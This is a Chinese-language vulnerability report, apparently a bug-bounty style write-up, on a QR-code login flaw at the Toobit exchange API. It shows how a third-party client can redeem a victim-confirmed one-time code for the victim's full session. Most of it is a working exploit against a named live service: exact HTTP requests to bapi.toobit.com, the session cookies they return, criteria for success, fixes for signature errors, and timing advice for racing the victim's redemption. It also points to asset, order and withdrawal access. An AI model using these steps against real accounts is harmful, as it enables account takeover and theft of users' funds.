# Toobit bapi 扫码登录：code 未绑定生成方 → 任意客户端抢占受害人会话

## 0. 结论
`/capi/v1/user/qr-code/login` 只把 16 位 `code` 当单次 bearer 使用，不校验兑换方身份、
也不比对生成时记录的任何元数据。任何在窗口期内持有 code 的客户端都能换到确认方（受害账号）
的完整登录会话（`au_token` / `au_token_v2` / `user_id` / `c_token`）。

同类系统通用判据：**generate 时记录并回显了 ip/userAgent，login 时却什么都没比对**，
这就是"服务端放弃绑定"的直接证据，不必等竞态。

## 1. 前置条件
1. 受害账号 A 已登录，并在 `POST /capi/v1/user/qr-code/authorize` 以 `op=2` 确认了该 code。
2. 攻击方在 A 确认之后、该 code 第一次被兑换之前拿到 code（QR 即 code 明文：拍照、截图、
   录屏、代理日志、前端埋点、客服工单附件均可）。
3. 请求必须携带该站 `tb-*` 签名头：query 至少包含 `r`、`Platform`、`c_token`（空串）、`__test__`，
   body 参与签名，签名带时间戳。签名不对一律 `30003`，与 code 有效性无关。
4. code 一次性：首次兑换成功后，任何人再用同一 code 都是 `400 {"code":30003}`。
   因此窗口 = 「A 确认后」到「首次兑换前」，不是无限期。

## 2. 复现步骤（四步闭环）

### R1 合法端生成 code（只为拿到 code，同时观察服务端记录了什么）
```
POST https://bapi.toobit.com/capi/v1/user/qr-code/generate
Content-Type: multipart/form-data; boundary=...
UA: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0

--boundary
Content-Disposition: form-data; name="dummy"

--boundary--
```
响应：
```json
{"code":200,"data":{"code":"FgigsSCHJlbv8kCK","ip":"186.39.103.249","userAgent":"Firefox 12 Linux","status":1}}
```
注意 `data.ip` / `data.userAgent` 被显式回显 —— 服务端确实保存了生成方元数据。

### R2 受害账号 A 确认
```
POST https://bapi.toobit.com/capi/v1/user/qr-code/authorize
Cookie: <A 的会话 cookie>
tb-* 签名头 ...

{"code":"FgigsSCHJlbv8kCK","op":2}
```
响应：`HTTP/2 200 {"code":200}`

### R3 抢兑（从未参与流程的第三方客户端）
全新 cookie jar、从未调用过 generate、UA 与生成方不同、空 Cookie：
```
POST https://bapi.toobit.com/capi/v1/user/qr-code/login
Cookie: (空)
UA: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36
tb-* 签名头 ...

{"code":"FgigsSCHJlbv8kCK","dayNoLoginFlag":false}
```
响应（成立判据）：
```
HTTP/2 200
{"code":200}
set-cookie: au_token=<JWT sub=810838299>
set-cookie: au_token_v2=<JWT sub=810838299,_ut=1,_pl=PC>
set-cookie: user_id=810838299
set-cookie: account_id=0
set-cookie: c_token=<REDACTED>
```
`sub` / `user_id` 等于受害账号 uid，即为完整会话，可直接访问该账号的业务接口。

### R4 一次性对照（证明窗口边界，排除"code 可反复用"的误判）
原生成方（或任意一方）再次调用 login，同一 code：
```
HTTP/2 400
{"code":30003,"msg":"Request parameter error"}
```
且不返回任何 `au_*` cookie → code 已被消费，一次性成立，风险窗口明确为「确认后至首次兑换前」。

## 3. 判据汇总
| 步骤 | 成立表现 | 不成立表现 |
|---|---|---|
| R1 generate | 200 且 data.code 为 16 位，回显 ip/userAgent/status | 403/风控/空 data |
| R2 authorize(op=2) | 200 {"code":200} | 非 200 或 code 不符 |
| R3 第三方 login | 200 + au_token/au_token_v2/user_id 的 sub 是受害 uid | 30003（签名/已消费）、或 200 但无 au_* |
| R4 复用 | 400 {"code":30003} | 仍 200 → 不是一次性，风险更高 |

## 4. 常见失败原因
- **恒 30003**：签名串字段/顺序错、body 未参与签名、时间戳过期、query 缺 `r`/`Platform`/`__test__`；
  先用自建 code 走通 R1→R2→R3 证明签名链路，再判断漏洞，避免把签名问题误报成"不存在"。
- **200 但无 au_\* cookie**：看响应头是否被中间层剥离；用 `-D -` 取原始头。
- **R2 后 R3 失败**：先确认 code 没被别人（包括生成端 App 自动兑换）提前消费。
- **不可无限重放**：同一 code 第二次必然 30003，测窗口必须掐在 A 确认后立即抢兑。

## 5. 影响与延伸
- 等价于"扫码登录的 QR 内容即账号登录凭证"，一次拍照/一次日志泄露即账号接管（可看资产/下单/提币链路）。
- 同类系统排查点：generate 是否返回 `ip/userAgent/token`；login 时是否比对生成会话/设备指纹/UA/IP；
  authorize 与 login 是否共用同一 code 而没有任何绑定 claim（自校验 JWT/签名 nonce 均可，但本实现完全没有）。
